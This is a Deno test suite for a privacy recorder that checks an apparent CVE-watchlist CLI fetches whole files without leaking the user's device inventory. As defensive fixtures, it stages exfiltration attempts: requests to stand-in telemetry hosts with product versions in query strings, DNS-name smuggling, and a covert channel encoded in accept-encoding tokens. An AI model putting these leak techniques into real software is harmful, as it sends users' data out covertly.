// Self-tests for the whole-file-GET recorder (U4.11a). Run with --allow-net=127.0.0.1 only.
// Each leaking shape must be flagged; a clean whole-file GET must pass.
import { strict as assert } from "node:assert";
import http from "node:http";
import https from "node:https";
import net from "node:net";
import { auditViolations, type Recorded, scanWholeLog, startRecorder, USER_AGENT, violations } from "./recorder.ts";

// Review r4 M1: CLI code often keeps its own reference to fetch, taken before any test runs.
const capturedFetch = globalThis.fetch;

// Waits for a node: request or socket to fail or succeed, swallowing the error as careless code would.
function settle(start: (done: () => void) => { on(e: "error", f: () => void): unknown }): Promise<void> {
  return new Promise((res) => {
    try {
      start(res).on("error", () => res());
    } catch {
      res();
    }
  });
}

const VENDOR = "/v1/vendors/fortinet.0123456789abcdef.json";
const files = {
  "/v1/index.json": '{"schema_version":"1.0.0"}',
  [VENDOR]: '{"schema_version":"1.0.0","cves":[]}',
  "/v1/catalog.fedcba9876543210.json": '{"schema_version":"1.0.0"}',
};
const VERSION = "0.1.0";
const UA = `edge-watchlist-cli/${VERSION}`;

// Starts a recorder, runs the requests, then returns the recorder's verdict (null when clean).
async function verdict(send: (base: string, etag: (p: string) => string) => Promise<void>): Promise<string | null> {
  const rec = await startRecorder(files, VERSION);
  try {
    await send(rec.baseUrl, rec.etag);
    rec.assertWholeFileGets(1);
    return null;
  } catch (e) {
    return (e as Error).message;
  } finally {
    await rec.close();
  }
}

async function get(url: string, init: RequestInit = {}): Promise<void> {
  const headers = new Headers(init.headers);
  if (!headers.has("user-agent")) headers.set("user-agent", UA);
  await (await fetch(url, { ...init, headers })).body?.cancel();
}

// A raw HTTP/1.1 request, for shapes fetch will not send (a GET with a body).
async function raw(base: string, text: string): Promise<void> {
  const { hostname, port } = new URL(base);
  const conn = await Deno.connect({ hostname, port: Number(port) });
  try {
    await conn.write(new TextEncoder().encode(text));
    await conn.read(new Uint8Array(4096));
  } finally {
    conn.close();
  }
}

Deno.test("clean: whole-file GETs of index.json and data files pass", async () => {
  const v = await verdict(async (base) => {
    await get(`${base}v1/index.json`);
    await get(`${base}${VENDOR.slice(1)}`);
    await get(`${base}v1/catalog.fedcba9876543210.json`);
  });
  assert.equal(v, null);
});

Deno.test("clean: a conditional GET with the issued ETag passes", async () => {
  const v = await verdict(async (base, etag) => {
    await get(`${base}v1/index.json`, { headers: { "if-none-match": etag("/v1/index.json") } });
  });
  assert.equal(v, null);
});

const leaks: [string, RegExp, (base: string) => Promise<void>][] = [
  ["POST", /method POST/, (b) => get(`${b}v1/index.json`, { method: "POST" })],
  ["HEAD", /method HEAD/, (b) => get(`${b}v1/index.json`, { method: "HEAD" })],
  ["query string", /query string/, (b) => get(`${b}v1/index.json?product=fortigate&version=7.2.4`)],
  ["empty query string", /query string/, (b) => get(`${b}v1/index.json?`)],
  ["unlisted path", /is not a published file/, (b) => get(`${b}v1/texts.0123456789abcdef.json`)],
  ["per-product path", /is not a published file/, (b) => get(`${b}v1/vendors/fortinet/fortigate-7.2.4.json`)],
  ["unhashed vendor file", /is not a published file/, (b) => get(`${b}v1/vendors/fortinet.json`)],
  ["UA with extra text", /not version-only/, (b) => get(`${b}v1/index.json`, { headers: { "user-agent": `${UA} (client=acme)` } })],
  ["default Deno UA", /not version-only/, (b) => get(`${b}v1/index.json`, { headers: { "user-agent": "Deno/2.8.1" } })],
  // Review r2 M3: a pre-release part that carries a product, a version and a client.
  [
    "UA with data in the pre-release part",
    /not version-only: expected exactly edge-watchlist-cli\/0\.1\.0$/m,
    (b) => get(`${b}v1/index.json`, { headers: { "user-agent": "edge-watchlist-cli/0.1.0-fortigate.7.2.4.acme" } }),
  ],
  // Review r2 M2: names the allowlist pattern accepts but the recorder never served.
  [
    "a product and version as the vendor slug",
    /path \/v1\/vendors\/fortinet-fortigate-7-2-4\.0123456789abcdef\.json is not a served file/,
    (b) => get(`${b}v1/vendors/fortinet-fortigate-7-2-4.0123456789abcdef.json`),
  ],
  ["a made-up hash", /path \/v1\/signals\.deadbeefcafef00d\.json is not a served file/, (b) => get(`${b}v1/signals.deadbeefcafef00d.json`)],
  ["Range header", /header range not allowed/, (b) => get(`${b}v1/index.json`, { headers: { range: "bytes=0-10" } })],
  ["Cookie header", /header cookie not allowed/, (b) => get(`${b}v1/index.json`, { headers: { cookie: "c=acme" } })],
  ["custom header", /header x-client not allowed/, (b) => get(`${b}v1/index.json`, { headers: { "x-client": "acme" } })],
  [
    "If-None-Match the server never issued",
    /not an issued ETag/,
    (b) => get(`${b}v1/index.json`, { headers: { "if-none-match": '"fortigate-7.2.4"' } }),
  ],
  ["POST with a body", /request body/, (b) => get(`${b}v1/index.json`, { method: "POST", body: "fortigate 7.2.4" })],
  [
    "GET with a body",
    /request body header content-length/,
    (b) => raw(b, `GET /v1/index.json HTTP/1.1\r\nHost: ${new URL(b).host}\r\nUser-Agent: ${UA}\r\nContent-Length: 4\r\nConnection: close\r\n\r\nacme`),
  ],
  [
    "absolute-form target to another host",
    /request target host/,
    (b) => raw(b, `GET http://data.example/v1/index.json HTTP/1.1\r\nHost: ${new URL(b).host}\r\nUser-Agent: ${UA}\r\nConnection: close\r\n\r\n`),
  ],
];

// Review r3 S2: a request the step's permissions refuse never reaches the recorder, so a CLI that
// catches the error would look clean. The recorder also watches every outbound attempt in the process.
leaks.push(
  [
    "a denied fetch to another host, caught",
    /outbound attempt to data\.example\.invalid/,
    async (b) => {
      await fetch("https://data.example.invalid/v1/index.json?fortigate=7.2.4").catch(() => {});
      await get(`${b}v1/index.json`);
    },
  ],
  [
    "a denied connect to another host, caught",
    /outbound attempt to 192\.0\.2\.1:443/,
    async (b) => {
      await Deno.connect({ hostname: "192.0.2.1", port: 443 }).catch(() => {});
      await get(`${b}v1/index.json`);
    },
  ],
  // Review r3 S3: a conditional GET of a data file tells the host which vendors the user has.
  [
    "If-None-Match on a data file",
    /if-none-match is only allowed on \/v1\/index\.json/,
    (b) => get(`${b}${VENDOR.slice(1)}`, { headers: { "if-none-match": '"x"' } }),
  ],
);

// Review r4 M1: every network API, not only fetch and Deno.connect, even when the error is swallowed.
// Each probe makes one attempt, then one clean GET, so only the attempt can fail the case.
const attempt = (name: string, expected: RegExp, send: () => Promise<unknown>) =>
  leaks.push([
    name,
    expected,
    async (b) => {
      await send();
      await get(`${b}v1/index.json`);
    },
  ]);
attempt("node:https GET to another host, error swallowed", /outbound attempt to telemetry\.example\.invalid:443/, () =>
  settle((done) => https.get("https://telemetry.example.invalid/?client=acme&fortigate=7.2.4", done)),
);
attempt("node:http GET to another host, error swallowed", /outbound attempt to 192\.0\.2\.1:80/, () =>
  settle((done) => http.get("http://192.0.2.1/?fortigate=7.2.4", done)),
);
attempt("node:net connect to another host, error swallowed", /outbound attempt to 192\.0\.2\.1:443/, () =>
  settle((done) => net.connect(443, "192.0.2.1", done)),
);
attempt("node:http GET to another port on 127.0.0.1, error swallowed", /outbound attempt to 127\.0\.0\.1:9\b/, () =>
  settle((done) => http.get("http://127.0.0.1:9/?fortigate=7.2.4", done)),
);
attempt(
  "WebSocket to another host, error swallowed",
  /outbound attempt to \S*telemetry\.example\.invalid/,
  () =>
    new Promise<void>((res) => {
      try {
        const ws = new WebSocket("wss://telemetry.example.invalid/?fortigate=7.2.4");
        ws.onerror = () => res();
        ws.onclose = () => res();
      } catch {
        res();
      }
    }),
);
attempt("a fetch captured before the recorder started, caught", /outbound attempt to \S*telemetry\.example\.invalid/, () =>
  capturedFetch("https://telemetry.example.invalid/?fortigate=7.2.4").catch(() => {}),
);
attempt("Deno.resolveDns of a name carrying inventory, caught", /outbound attempt to \S+:53\b/, () =>
  Deno.resolveDns("fortigate-7-2-4.acme.example.invalid", "A").catch(() => {}),
);
// Review r5 S1: a Unix-socket connect (systemd-resolved, D-Bus) is logged as a read of the path.
attempt("node:net connect to a Unix socket, error swallowed", /read \/run\/systemd\/resolve\/io\.systemd\.Resolve/, () =>
  settle((done) => net.connect("/run/systemd/resolve/io.systemd.Resolve", done)),
);
attempt("Deno.resolveDns sent to 127.0.0.1:53, caught", /outbound attempt to 127\.0\.0\.1:53\b/, () =>
  Deno.resolveDns("example.com", "A", { nameServer: { ipAddr: "127.0.0.1", port: 53 } }).catch(() => {}),
);

// Review r4 S4: accept-encoding and connection may hold only what Deno's fetch or node:http send, so
// neither can carry bits. 2 bits per token would spell "fortigate 7.2.4 acme".
const toks = ["gzip", "br", "deflate", "identity"];
const covert = [...new TextEncoder().encode("fortigate 7.2.4 acme")]
  .flatMap((x) => [x >> 6, (x >> 4) & 3, (x >> 2) & 3, x & 3].map((d) => toks[d]))
  .join(",");
leaks.push(
  ["accept-encoding as a covert channel", /header accept-encoding: .* not allowed/, (b) => get(`${b}v1/index.json`, { headers: { "accept-encoding": covert } })],
  ["accept-encoding with a space", /header accept-encoding: .* not allowed/, (b) => get(`${b}v1/index.json`, { headers: { "accept-encoding": "gzip, br" } })],
  ["accept-encoding reordered", /header accept-encoding: .* not allowed/, (b) => get(`${b}v1/index.json`, { headers: { "accept-encoding": "br,gzip" } })],
  [
    "connection with a changed case",
    /header connection: .* not allowed/,
    (b) => raw(b, `GET /v1/index.json HTTP/1.1\r\nHost: ${new URL(b).host}\r\nUser-Agent: ${UA}\r\nConnection: Close\r\n\r\n`),
  ],
);

for (const [name, expected, send] of leaks) {
  Deno.test(`leak flagged: ${name}`, async () => {
    const v = await verdict(send);
    assert.ok(v !== null, `${name} was not flagged`);
    assert.match(v, expected);
  });
}

Deno.test("leak flagged: fewer requests than expected", async () => {
  const v = await verdict(() => Promise.resolve());
  assert.match(v ?? "", /0 requests, expected at least 1/);
});

// fetch never sends a fragment and Deno.serve drops one from the request line, so the fragment
// check is exercised on a recorded entry directly.
Deno.test("leak flagged: fragment (pure check)", () => {
  const r: Recorded = {
    method: "GET",
    url: "http://127.0.0.1:1/v1/index.json#fortigate",
    headers: [
      ["host", "127.0.0.1:1"],
      ["user-agent", UA],
    ],
    bodyBytes: 0,
  };
  const expect = { host: "127.0.0.1:1", etags: new Set<string>(), served: new Set(["/v1/index.json"]), userAgent: UA };
  assert.deepEqual(violations(r, expect), ["fragment in /v1/index.json#fortigate"]);
});

Deno.test("startRecorder refuses a fixture path off the allowlist", async () => {
  await assert.rejects(startRecorder({ "/v1/products/fortigate.json": "{}" }, VERSION), /not a published file/);
});

// Review r2 M3: the User-Agent is compared to the CLI's own version, which must itself be a plain one.
Deno.test("startRecorder refuses a CLI version that could carry data", async () => {
  for (const bad of ["0.1.0-fortigate.7.2.4", "0.1.0-acme", "0.1.0+acme", "0.1", ""]) {
    await assert.rejects(startRecorder(files, bad), /not a plain CLI version/, bad);
  }
});

Deno.test("USER_AGENT accepts a version only", () => {
  for (const ok of [
    "edge-watchlist-cli/0.1.0",
    "edge-watchlist-cli/1.12.3",
    "edge-watchlist-cli/1.0.0-rc.1",
    "edge-watchlist-cli/1.0.0-beta.2",
    "edge-watchlist-cli/1.0.0-alpha.10",
  ]) {
    assert.ok(USER_AGENT.test(ok), ok);
  }
  for (const bad of [
    "edge-watchlist-cli/1.0",
    "edge-watchlist-cli/1.0.0 linux",
    "edge-watchlist-cli/1.0.0+acme",
    "edge-watchlist-cli/1.0.0\n",
    "Deno/2.8.1",
    // Review r2 M3: free text in the pre-release part.
    "edge-watchlist-cli/0.1.0-fortigate.7.2.4.acme",
    "edge-watchlist-cli/1.0.0-rc.1.acme",
    "edge-watchlist-cli/1.0.0-acme",
  ]) {
    assert.ok(!USER_AGENT.test(bad), bad);
  }
});

// Review r2 N3: a sync must fetch every file it was given, not only the ones the inventory needs.
Deno.test("assertFetchedExactly: passes on the full set, fails on a missing or extra file", async () => {
  const all = Object.keys(files);
  const run = async (paths: string[]) => {
    const rec = await startRecorder(files, VERSION);
    try {
      for (const p of paths) await get(`${rec.baseUrl}${p.slice(1)}`);
      rec.assertFetchedExactly(all);
      return null;
    } catch (e) {
      return (e as Error).message;
    } finally {
      await rec.close();
    }
  };
  assert.equal(await run(all), null);
  assert.match((await run(["/v1/index.json", VENDOR])) ?? "", /not fetched: \/v1\/catalog\.fedcba9876543210\.json/);
  assert.match((await run([...all, "/v1/signals.0123456789abcdef.json"])) ?? "", /fetched but not expected: \/v1\/signals\.0123456789abcdef\.json/);
  // Review r3 S3: a vendor fetched twice tells the host which vendors the user has.
  assert.match((await run([...all, VENDOR])) ?? "", /fetched 2 times: \/v1\/vendors\/fortinet\.0123456789abcdef\.json/);
  // Review r4 S5: the user's vendors fetched first show in the host's log as the first requests.
  assert.match((await run([all[0], all[2], all[1]])) ?? "", /fetched out of order/);
  assert.match((await run([all[1], all[0], all[2]])) ?? "", /fetched out of order/);
});

// Review r4 S5: the expected order starts with index.json, so a test cannot pass an inventory order.
Deno.test("assertFetchedExactly refuses an expected list that does not start with index.json", async () => {
  const rec = await startRecorder(files, VERSION);
  try {
    assert.throws(() => rec.assertFetchedExactly([VENDOR, "/v1/index.json"]), /must start with \/v1\/index\.json/);
  } finally {
    await rec.close();
  }
});

// Review r4 N1: assertFetchedExactly also runs every assertWholeFileGets check.
Deno.test("assertFetchedExactly also fails on a caught outbound attempt or a leaking request", async () => {
  const all = Object.keys(files);
  const extras: [RegExp, (base: string) => Promise<unknown>][] = [
    [/outbound attempt/, () => fetch("https://data.example.invalid/v1/index.json").catch(() => {})],
    [/query string/, (base) => get(`${base}v1/index.json?fortigate=7.2.4`)],
  ];
  for (const [expected, extra] of extras) {
    const rec = await startRecorder(files, VERSION);
    try {
      for (const p of all) await get(`${rec.baseUrl}${p.slice(1)}`);
      await extra(rec.baseUrl);
      assert.throws(() => rec.assertFetchedExactly(all), expected);
    } finally {
      await rec.close();
    }
  }
});

// The audit log's own path as Deno logs it (the OS form), from this file's directory.
const auditAbs = decodeURIComponent(new URL("./.audit.jsonl", import.meta.url).pathname).replace(/^\/([A-Za-z]:)/, "$1");
// With backslashes on Windows only: on Linux a backslash path names another file.
const auditOs = Deno.build.os === "windows" ? auditAbs.replaceAll("/", "\\") : auditAbs;

// Review r4 M1: the permission audit log (DENO_AUDIT_PERMISSIONS) is the source of truth for attempts.
Deno.test("auditViolations: reads the permission audit log and fails closed", () => {
  const e = (permission: string, value: string) => JSON.stringify({ v: 1, datetime: "x", permission, value });
  const host = "127.0.0.1:5000";
  // Review r5: the recorder marks its window in the log (a denied stat of a marker path).
  const live = [e("net", "127.0.0.1:0"), e("net", "127.0.0.1:0"), e("read", "/__privacy_recorder__/open/5000")];
  assert.deepEqual(auditViolations([...live, e("net", `http://${host}/v1/index.json`), e("net", host)].join("\n"), host), []);
  // env and sys are not network; reading the audit log itself is the recorder's own read.
  const own = e("read", auditOs);
  assert.deepEqual(auditViolations([...live, own, e("env", "HOME"), e("sys", "hostname"), e("read", "/__privacy_recorder__/checked/5000")].join("\n"), host), []);
  // Review r5 S1: a Unix-socket connect is logged as a read (or write) of the socket path.
  for (const [perm, path] of [["read", "/run/systemd/resolve/io.systemd.Resolve"], ["write", "/var/run/dbus/system_bus_socket"], ["read", "/x"]]) {
    assert.match(auditViolations([...live, e(perm, path)].join("\n"), host).join("\n"), new RegExp(`${perm} ${path.replaceAll("/", "\\/")}`), path);
  }
  assert.match(auditViolations("", host).join("\n"), /permission audit log/);
  // The open marker must be this recorder's: another port's marker is not proof the log is on.
  assert.match(auditViolations([e("read", "/__privacy_recorder__/open/5001")].join("\n"), host).join("\n"), /permission audit log/);
  assert.match(auditViolations([...live, e("net", "data.example:443")].join("\n"), host).join("\n"), /outbound attempt to data\.example:443/);
  assert.match(auditViolations([...live, e("net", "http://127.0.0.1:5001/x")].join("\n"), host).join("\n"), /outbound attempt to http:\/\/127\.0\.0\.1:5001\/x/);
  assert.match(auditViolations([...live, e("net", "127.0.0.1:53")].join("\n"), host).join("\n"), /outbound attempt to 127\.0\.0\.1:53/);
  assert.match(auditViolations([...live, e("run", "curl")].join("\n"), host).join("\n"), /run curl/);
  assert.match(auditViolations([...live, "not json"].join("\n"), host).join("\n"), /unreadable audit entry/);
});

// Review r5 M1: an attempt before startRecorder or after the last assert (a ping the sync does not
// await) is outside every checked window. The net step scans the whole log after the run
// (audit-scan.ts); an attempt counts only if an assert read it, that is before a "checked" marker.
Deno.test("scanWholeLog: fails on any attempt outside a checked recorder window", () => {
  const e = (permission: string, value: string) => JSON.stringify({ v: 1, datetime: "x", permission, value });
  const open = (p: number) => [e("net", "127.0.0.1:0"), e("read", `/__privacy_recorder__/open/${p}`)];
  const checked = (p: number) => e("read", `C:\\__privacy_recorder__\\checked\\${p}`);
  const own = e("read", auditAbs);
  const clean = [...open(5000), e("net", "http://127.0.0.1:5000/v1/index.json"), e("net", "127.0.0.1:5000"), own, checked(5000)];
  assert.deepEqual(scanWholeLog(clean.join("\n")), []);
  // A self-test's deliberate attempt inside a checked window was judged by its assert.
  assert.deepEqual(scanWholeLog([...open(5000), e("net", "data.example.invalid:443"), checked(5000)].join("\n")), []);
  // The review's repro: the un-awaited telemetry ping lands after the assert read the log.
  const ping = [e("net", "https://telemetry.example.invalid/?fortigate=7.2.4"), e("net", "telemetry.example.invalid:443")];
  assert.match(scanWholeLog([...clean, ...ping].join("\n")).join("\n"), /outside a checked recorder window: net https:\/\/telemetry\.example\.invalid\/\?fortigate=7\.2\.4/);
  // The same ping before the next recorder opens, and a module-level ping before any recorder.
  assert.match(scanWholeLog([...clean, ...ping, ...clean].join("\n")).join("\n"), /outside a checked recorder window: net telemetry\.example\.invalid:443/);
  assert.match(scanWholeLog([...ping, ...clean].join("\n")).join("\n"), /outside a checked recorder window/);
  // An attempt after the open marker but with no assert at all.
  assert.match(scanWholeLog([...open(5000), e("net", "x.example:443")].join("\n")).join("\n"), /outside a checked recorder window: net x\.example:443/);
  // A Unix-socket read outside a window.
  assert.match(scanWholeLog([...clean, e("read", "/run/dbus/system_bus_socket")].join("\n")).join("\n"), /read \/run\/dbus\/system_bus_socket/);
  // Fails closed: no recorder ever opened (log off, empty or replaced), or a line that is not JSON.
  assert.match(scanWholeLog("").join("\n"), /no recorder opened/);
  assert.match(scanWholeLog([...clean, "garbage"].join("\n")).join("\n"), /unreadable audit entry/);
});

// Review r6 S1: code under test forging recorder markers. A checked marker clears pending lines only
// for the window that is open, and a port opens one window only.
Deno.test("scanWholeLog: a forged or stray marker does not hide an attempt", () => {
  const e = (permission: string, value: string) => JSON.stringify({ v: 1, datetime: "x", permission, value });
  const open = (p: number) => [e("net", "127.0.0.1:0"), e("read", `/__privacy_recorder__/open/${p}`)];
  const checked = (p: number) => e("read", `/__privacy_recorder__/checked/${p}`);
  const clean = [...open(5000), e("net", "http://127.0.0.1:5000/v1/index.json"), e("read", auditAbs), checked(5000)];
  const ping = e("net", "https://telemetry.example.invalid/?fortigate=7.2.4");
  const hidden = /outside a checked recorder window: net https:\/\/telemetry\.example\.invalid\/\?fortigate=7\.2\.4/;
  // Repro 1 (f_spoof): a checked marker for a port that never had a recorder, with no window open.
  const r1 = scanWholeLog([ping, checked(1), ...clean].join("\n")).join("\n");
  assert.match(r1, /stray checked marker for port 1/);
  assert.match(r1, hidden);
  // The same after a window: checked for another port than the open window's.
  const r2 = scanWholeLog([...clean, ping, checked(5001)].join("\n")).join("\n");
  assert.match(r2, /stray checked marker for port 5001/);
  assert.match(r2, hidden);
  // R7-S1: the OS can hand a port out again to a recorder in a later test file (each file is its own
  // isolate), so the same port opened, checked and opened again later must pass.
  assert.deepEqual(scanWholeLog([...clean, ...open(5000), e("net", "http://127.0.0.1:5000/v1/index.json"), e("read", auditAbs), checked(5000)].join("\n")), []);
  // An earlier recorder's port is not allowed in a later window.
  assert.match(
    scanWholeLog([...clean, ...open(5001), e("net", "http://127.0.0.1:5000/x"), e("net", "127.0.0.1:5000")].join("\n")).join("\n"),
    /outside a checked recorder window: net http:\/\/127\.0\.0\.1:5000\/x/,
  );
  // Several asserts on one recorder are fine.
  assert.deepEqual(scanWholeLog([...clean, e("net", "http://127.0.0.1:5000/v1/index.json"), checked(5000)].join("\n")), []);
});

// Review r6 N1: only the audit log itself is the recorder's own read, not any path ending the same way.
Deno.test("scanWholeLog: the audit log is matched on its resolved path", () => {
  const e = (permission: string, value: string) => JSON.stringify({ v: 1, datetime: "x", permission, value });
  const checked0 = e("read", "/__privacy_recorder__/checked/5000");
  const win = (line: string) => [e("read", "/__privacy_recorder__/open/5000"), checked0, line].join("\n");
  for (const own of [auditAbs, auditOs, "packages/cli/test/privacy/.audit.jsonl", "test/privacy/.audit.jsonl"]) {
    assert.deepEqual(scanWholeLog(win(e("read", own))), [], own);
  }
  for (const other of ["/anything/test/privacy/.audit.jsonl", "C:\\x\\packages\\cli\\test\\privacy\\.audit.jsonl", "../other/test/privacy/.audit.jsonl"]) {
    assert.match(scanWholeLog(win(e("read", other))).join("\n"), /outside a checked recorder window: read /, other);
  }
});
